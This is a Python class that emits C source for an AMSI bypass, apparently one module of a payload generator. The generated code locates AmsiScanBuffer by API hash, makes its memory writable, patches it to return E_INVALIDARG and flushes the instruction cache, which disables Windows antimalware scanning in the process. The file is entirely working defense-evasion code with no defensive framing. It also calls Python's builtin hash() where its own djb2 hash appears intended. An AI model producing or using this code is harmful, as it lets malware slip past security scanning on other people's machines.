class AmsiBypass:
    def __init__(self, prefix="GC"):
        self.prefix = prefix
        self.name = "amsi_bypass"
        self.description = "AMSI Bypass patches AmsiScanBuffer to return E_INVALIDARG"

    def generate_header_declaration(self):
        return f"EXTERN_C BOOL {self.prefix}_PatchAmsi(VOID);"

    def generate_helpers(self):
        p = self.prefix
        return f"""
static PVOID {p}_GetAmsiBase(VOID) {{
    HMODULE hAmsi = GetModuleHandleA("amsi.dll");
    if (!hAmsi) {{
        hAmsi = LoadLibraryA("amsi.dll");
        if (!hAmsi) return NULL;
    }}
    return hAmsi;
}}
"""

    def generate_implementation(self, hash_amsi_scan_buffer):
        p = self.prefix
        return f"""
BOOL {p}_PatchAmsi(VOID) {{
    PVOID pAmsi = {p}_GetAmsiBase();
    if (!pAmsi) return TRUE;

    PVOID pTarget = {p}_GetProcByHash(pAmsi, 0x{hash_amsi_scan_buffer:08X}U);
    if (!pTarget) return FALSE;

    DWORD oldProt = 0;
    if (!VirtualProtect(pTarget, 16, PAGE_EXECUTE_READWRITE, &oldProt))
        return FALSE;

    PBYTE patch = (PBYTE)pTarget;
    patch[0] = 0xB8u;
    *(DWORD*)(patch + 1) = 0x80070057u;
    patch[5] = 0xC3u;

    DWORD tmpProt = 0;
    VirtualProtect(pTarget, 16, oldProt, &tmpProt);

    if (pAmsi) {{
        HMODULE hTest = GetModuleHandleA("ntdll.dll");
        if (hTest) {{
            typedef NTSTATUS (NTAPI *pfnNtFlushInstructionCache)(HANDLE, PVOID, SIZE_T);
            pfnNtFlushInstructionCache pFlush = (pfnNtFlushInstructionCache){p}_GetProcByHash(hTest, 0x{hash("NtFlushInstructionCache"):08X}U);
            if (pFlush) pFlush((HANDLE)-1, pTarget, 16);
        }}
    }}

    return TRUE;
}}
"""

    def hash(self, name):
        h = 5381
        for c in name:
            h = ((h << 5) + h) + ord(c)
        return h & 0xFFFFFFFF
